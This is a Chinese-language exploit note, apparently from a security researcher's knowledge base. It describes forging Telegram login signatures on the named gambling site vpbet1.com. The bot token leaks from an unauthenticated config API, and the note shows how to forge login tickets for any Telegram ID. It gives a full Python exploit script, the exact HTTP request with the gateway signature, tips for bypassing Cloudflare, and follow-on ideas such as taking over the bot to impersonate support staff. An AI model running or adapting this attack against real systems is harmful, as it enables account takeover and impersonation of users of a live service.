# vpbet1 变体：Telegram 登录签名伪造（主域 botToken + /api/web share 网关签名）

## 与既有条目的关系（先读这段，避免重复踩坑）
- kb id 1339 已沉淀同一套 EaglePOP 白标代码的 `tripartLogin` Telegram 签名伪造（eaglepop.us）。
  算法、错误码（`10041018`）、阴/阳性判据完全一致，可对照阅读，不要重复手搓。
- **本条是可复用的部署变体，差异有三点**：
  1. **密钥来源不同**：1339 的规则是「必须用 `data.appLoginDomain.domainConfig.botToken` + `domain` 填登录域」；
     vpbet1 实测通过的是 **主域 `data.domainConfig.botToken`（botName=`vpbet1_com_bot`）** +
     **`domain` 填主站 `https://vpbet1.com`**（不是 login 子域）。
     → 通用打法：把 `domainConfig` 与 `appLoginDomain.domainConfig` 两套 token 都取出来，**逐套试**；
     品牌不同、绑定的那套不同，不要照抄别家结论。
  2. **多一层网关签名**：`/api/web` 网关要求 `share` 头 + 平台头（`tid/channel/areaCode/flinkServerRegion/language`），
     缺失直接 `10301000 Parameter validation failed`。share 算法来自同一接口泄露的盐，见 kb id 1335。
  3. **明确验证了服务端不校验 `auth_date` 时效**（1 天前的时间戳仍 `code=0`），且 `type` 必须为**字符串** `"telegram"`
     （数字 `2` / 字符串 `"2"` 一律 `10041018`）。

## 一句话
`/api/web/hall/platform` 匿名回吐平台自己的 Telegram bot token；该 token 就是登录签名
`secret_key = SHA256(bot_token)` 的密钥。于是可离线为**任意** Telegram ID 算合法 `hash`，
`POST /api/web/tripartLogin` 返回 `code=0` + `tripartiteCode`（登录票据），实现任意身份登录/注册，
无需真实 Telegram 账号、无需验证码、无需受害者交互。

## 前置条件
1. 匿名可读 `POST https://<TARGET>/api/web/hall/platform {"domain":"https://<TARGET>","shareCode":""}`：
   - `data.domainConfig`（字符串化 JSON）→ `botId` / `botName` / `botToken`（本案 `vpbet1_com_bot`）
   - `data.shareChatMessage` / `data.shareChatRoomMessage`（本案 `jackpot` / `bonus`，算 share 用）
   - 备选：`data.appLoginDomain.domainConfig`（别家品牌可能用这套）
   取数细节见 kb id 1329（`eaglepop-hall-platform-unauth-config-leak-*`）。
2. 目标 Telegram 身份已绑定平台时 `isNewRegister=false`（直接接管）；未绑定时服务端顺带建号。
3. 出口能访问 `vpbet1.com`；本机挂系统代理时 curl 加 `--noproxy '*'`、python 侧 unset `http(s)_proxy`，
   否则请求可能被本地 mitmproxy 改写/接管。

## 算法（Telegram Login Widget 标准）
```
secret_key        = SHA256(bot_token)                      # 32 字节 digest，不是 hex 字符串
data_check_string = "\n".join(f"{k}={v}" for k, v in sorted(fields.items()) if k != "hash")
hash              = HMAC_SHA256(secret_key, data_check_string).hexdigest()   # 小写
```
`fields` 必须与 `loginInfo` 里的对象**完全一致**（多一个或少一个字段都会失败）：
本案为 `id` / `first_name` / `last_name` / `username` / `photo_url` / `auth_date`。

## 网关 share 签名（本条相对 1339 的新增门槛）
```
share = md5( md5(shareChatMessage) + s + md5(shareChatRoomMessage) )
s     = 有 body 时为 body 的 sort_keys 紧凑 JSON（recommended: 签名与发送用同一份字节）
本案 s = json.dumps(body, sort_keys=True, separators=(",",":"), ensure_ascii=False)
```
完整算法、差分校准方法与边界（绕过的是网关校验层，用户态接口仍校验登录态）见 kb id 1335
（`eaglepop-vpbet-share-signature-offline-forgery-md5`）。

## 完整请求（实测形状）
```
POST /api/web/tripartLogin HTTP/2
Host: vpbet1.com
Content-Type: application/json
tid: 10
channel: 1000
areaCode: US
flinkServerRegion: US
language: en
share: <md5(md5(shareChatMessage) + compact_json_body + md5(shareChatRoomMessage))>

{"type":"telegram","domain":"https://vpbet1.com","loginInfo":"{\"id\":\"7000000001\",\"first_name\":\"Test\",\"last_name\":\"User\",\"username\":\"testuser7000000001\",\"photo_url\":\"https://t.me/i/userpic/320/x.jpg\",\"auth_date\":\"<ts>\",\"hash\":\"<HMAC_SHA256(SHA256(botToken), dcs)>\"}"}
```
成功回显：
```json
HTTP 200 {"code":0,"data":{"isNewRegister":false,"tripartiteCode":"7000000001"},"message":"success"}
```

## 复现脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""vpbet1 / EaglePOP 白标：Telegram 登录签名伪造 → /api/web/tripartLogin 任意身份登录

用法:
  python3 vpbet1_telegram_tripartlogin_forge.py \
      --target https://<TARGET> --token '<BOT_ID>:<BOT_TOKEN>' --tg-id 7000000001

说明:
  - --domain 默认等于 --target（本案主站域即可过签）；别家品牌若主域 token 失败，
    把 --token/--domain 换成 data.appLoginDomain 那一套。
  - 脚本自动从 hall/platform 取 share 盐并计算 share，签名与发送使用同一份 body 字节。
"""
import argparse, hashlib, hmac, json, sys, time, urllib.error, urllib.request


def md5(s):
    return hashlib.md5(s.encode("utf-8")).hexdigest()


def http_json(url, body_bytes, headers=None, timeout=25):
    h = {"Content-Type": "application/json", "Accept": "application/json",
         "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")}
    if headers:
        h.update(headers)
    req = urllib.request.Request(url, data=body_bytes, headers=h, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def get_platform(target):
    body = json.dumps({"domain": target, "shareCode": ""}).encode()
    _, raw = http_json(target.rstrip("/") + "/api/web/hall/platform", body)
    return json.loads(raw)["data"]


def build_login_info(token, tg_id, first_name="Test", last_name=None,
                     username=None, photo_url=None, auth_date=None):
    fields = {
        "id": str(tg_id),
        "first_name": first_name,
        "username": username or ("testuser%s" % tg_id),
        "auth_date": str(auth_date if auth_date is not None else int(time.time())),
        "photo_url": photo_url or "https://t.me/i/userpic/320/x.jpg",
    }
    if last_name:
        fields["last_name"] = last_name
    # dcs: 字典序、'\n' 连接、k=v 原样、排除 hash；字段集合必须与 loginInfo 一致
    dcs = "\n".join("%s=%s" % (k, fields[k]) for k in sorted(fields) if k != "hash")
    secret = hashlib.sha256(token.encode("utf-8")).digest()      # digest, 不是 hex
    fields["hash"] = hmac.new(secret, dcs.encode("utf-8"), hashlib.sha256).hexdigest()
    return fields, dcs


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="站点根，如 https://vpbet1.com")
    ap.add_argument("--domain", default=None,
                    help="body.domain；默认=--target（本案主站域即可）")
    ap.add_argument("--token", required=True, help="hall/platform 泄露的 botToken '<id>:AA...'")
    ap.add_argument("--tg-id", default="7000000001")
    ap.add_argument("--first-name", default="Test")
    ap.add_argument("--last-name", default="User")
    ap.add_argument("--username", default=None)
    ap.add_argument("--photo-url", default=None)
    ap.add_argument("--auth-date", type=int, default=None)
    ap.add_argument("--tid", default="10")
    ap.add_argument("--channel", default="1000")
    ap.add_argument("--area-code", default="US")
    ap.add_argument("--region", default="US")
    ap.add_argument("--language", default="en")
    a = ap.parse_args()

    target = a.target.rstrip("/")
    domain = (a.domain or target).rstrip("/")

    plat = get_platform(target)
    salt_chat = plat.get("shareChatMessage")
    salt_room = plat.get("shareChatRoomMessage")
    print("[*] salt.chat=%r md5=%s" % (salt_chat, md5(salt_chat)))
    print("[*] salt.room=%r md5=%s" % (salt_room, md5(salt_room)))

    login_info, dcs = build_login_info(
        a.token, a.tg_id, a.first_name, a.last_name, a.username, a.photo_url, a.auth_date)
    print("[*] data_check_string = %r" % dcs)
    print("[*] hash = %s" % login_info["hash"])

    payload = {"type": "telegram", "domain": domain,
               "loginInfo": json.dumps(login_info, separators=(",", ":"), ensure_ascii=False)}
    # 签名与发送必须是同一份字节
    raw = json.dumps(payload, sort_keys=True, separators=(",", ":"),
                     ensure_ascii=False).encode("utf-8")
    share = md5(md5(salt_chat) + raw.decode("utf-8") + md5(salt_room))
    print("[*] share = %s" % share)

    headers = {"share": share, "tid": a.tid, "channel": a.channel,
               "areaCode": a.area_code, "flinkServerRegion": a.region,
               "language": a.language}
    status, body = http_json(target + "/api/web/tripartLogin", raw, headers)
    print("[+] HTTP %s" % status)
    print(body)

    try:
        j = json.loads(body)
    except Exception:
        return 1
    if str(j.get("code")) == "0":
        d = j.get("data") or {}
        print("[+] SUCCESS isNewRegister=%s tripartiteCode=%s"
              % (d.get("isNewRegister"), d.get("tripartiteCode")))
        return 0
    if str(j.get("code")) == "10041018":
        print("[-] 签名校验失败：换另一套 botToken(domainConfig/appLoginDomain) / 核对 dcs 与字段集合 / hash 小写 hex / type 必须字符串 telegram")
    elif str(j.get("code")) == "10301000":
        print("[-] 网关参数校验：share 头缺失或算法/序列化不一致（见 kb 1335）")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## 判据汇总
| 现象 | 结论 |
|---|---|
| `code=0` + `data.tripartiteCode` | 伪造签名被接受，拿到登录票据（认证绕过成立） |
| `isNewRegister=false` | TG 身份已绑定 → 接管既有账号 |
| `isNewRegister=true` | 任意 TG 身份无验证码建号 |
| `code=10041018` | 校验在位：token 选错 / dcs 不一致 / hash 非小写 hex / type 非字符串 "telegram" |
| `code=10301000` | 网关 share 头缺失或算法不对（见 kb 1335） |
| `getMe ok=true` | token 有效、bot 可被接管（加分项，非必需） |

## 阴性对照（必做）
同一份 `loginInfo`，仅把 `hash` 改成 64 个 `0`（或用假 token 计算的值）→
```json
{"code":10041018,"message":"Third-party login verification failed"}
```
这证明 `code=0` 来自签名校验通过，而不是服务端对任意请求放行。

## 边界与失败时的常见原因
- **token 选错（最高频）**：本目标用主域 `domainConfig.botToken`（`vpbet1_com_bot`）通过，别家品牌可能只认
  `appLoginDomain.domainConfig.botToken`；两套都取出来逐套试，不要跨品牌硬编码。
- **`domain` 填错**：本案填主站 `https://vpbet1.com` 即通过；别家可能需要登录域。
- **dcs 拼接错误**：必须按 key 字典序、`\n` 连接、`k=v` 原样、排除 `hash`，且字段集合与 `loginInfo` 完全一致。
- **secret 取错**：必须是 `SHA256(token)` 的 **digest**（32 字节），不是 hex 字符串；输出 hash 小写 hex。
- **`type` 类型**：必须字符串 `"telegram"`；数字 `2` / 字符串 `"2"` 都返回 `10041018`（此前同类 us 域全阴性的部分原因）。
- **`auth_date`**：本目标不校验时效，1 天前仍通过；换目标时仍建议先用当前时间，再单独做时效探针。
- **share 签名**：body 序列化（排序/紧凑/转义）必须与签名时逐字节一致；先用 `10301000 → 业务错误` 差分校准。
- **Cloudflare**：JS challenge / 1020 → `--http1.1` + 浏览器 UA 或换出口 IP；代理环境务必 `--noproxy '*'`。

## 影响与延伸
- 认证完全绕过：不需要真实 Telegram 账号、不需要验证码、不需要受害者交互，任意 `id` 均可生成票据。
- 同一泄漏配置里的 `agentId` / `channelId` / `tid` / `shareCode` 可用于继续定位代理/渠道后台与出款参数（kb 1329）。
- 该 botToken 本身可直接接管机器人（`getMe` 有效、`getUpdates` 为空、无 webhook）→ 可 `sendMessage` 冒充客服、
  或日后接收真实登录验证消息。
- **落地范围声明**：本条只验证到「拿到 `tripartiteCode` 登录票据」，票据 → 会话 → 出款/代付链路未验证，
  不要据此宣称资金面已打通。
